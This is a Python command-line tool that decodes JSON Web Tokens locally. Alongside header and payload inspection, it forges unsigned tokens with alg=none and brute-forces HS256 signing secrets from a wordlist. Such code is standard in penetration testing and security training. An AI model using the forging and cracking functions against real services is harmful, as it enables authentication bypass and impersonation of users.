#!/usr/bin/env python3
"""Decode JWTs locally in CLI without sending tokens to online services.

Supports header/payload inspection, alg=none forging, and HS256 secret brute-forcing
using Python's standard library only.
"""

import argparse
import base64
import hashlib
import hmac
import json
import sys


def b64url_decode(data: str) -> bytes:
    """Decode Base64URL string with automatic padding."""
    padding = "=" * (-len(data) % 4)
    return base64.urlsafe_b64decode(data + padding)


def b64url_encode(data: bytes) -> str:
    """Encode bytes to unpadded Base64URL string."""
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def decode_jwt(token: str) -> tuple[dict, dict, str]:
    """Return (header, payload, signature_b64) from a JWT string."""
    parts = token.strip().split(".")
    if len(parts) != 3:
        raise ValueError(f"Expected 3 JWT segments, got {len(parts)}")
    header = json.loads(b64url_decode(parts[0]).decode("utf-8"))
    payload = json.loads(b64url_decode(parts[1]).decode("utf-8"))
    return header, payload, parts[2]


def crack_hs256(token: str, wordlist_path: str) -> str | None:
    """Try secrets from a wordlist against an HS256 JWT."""
    parts = token.strip().split(".")
    if len(parts) != 3:
        raise ValueError("Invalid JWT format")
    signing_input = f"{parts[0]}.{parts[1]}".encode("ascii")
    target_sig = parts[2]

    with open(wordlist_path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            secret = line.rstrip("\r\n")
            sig = b64url_encode(
                hmac.new(secret.encode("utf-8"), signing_input, hashlib.sha256).digest()
            )
            if hmac.compare_digest(sig, target_sig):
                return secret
    return None


def forge_none(header: dict, payload: dict) -> str:
    """Forge an unsigned JWT with alg=none."""
    forged_header = {**header, "alg": "none"}
    h_b64 = b64url_encode(json.dumps(forged_header, separators=(",", ":")).encode())
    p_b64 = b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h_b64}.{p_b64}."


def main() -> int:
    parser = argparse.ArgumentParser(description="Local JWT decoder & HS256 helper")
    parser.add_argument("token", help="JWT token string (or '-' to read from stdin)")
    parser.add_argument("-w", "--wordlist", help="Wordlist path to crack HS256 secret")
    parser.add_argument(
        "--none", action="store_true", help="Output forged token with alg=none"
    )
    args = parser.parse_args()

    token = sys.stdin.read().strip() if args.token == "-" else args.token.strip()
    try:
        header, payload, sig = decode_jwt(token)
    except Exception as exc:
        print(f"Error decoding JWT: {exc}", file=sys.stderr)
        return 1

    print("=== HEADER ===")
    print(json.dumps(header, indent=2))
    print("=== PAYLOAD ===")
    print(json.dumps(payload, indent=2))
    print(f"=== SIGNATURE ===\n{sig or '<empty>'}")

    if args.none:
        print("\n=== FORGED (alg=none) ===")
        print(forge_none(header, payload))

    if args.wordlist:
        if header.get("alg") != "HS256":
            print(
                f"\n[!] Token alg is {header.get('alg')}, wordlist crack only supports HS256.",
                file=sys.stderr,
            )
            return 1
        secret = crack_hs256(token, args.wordlist)
        if secret is not None:
            print(f"\n[+] Secret found: {secret!r}")
        else:
            print("\n[-] Secret not found in wordlist.")

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
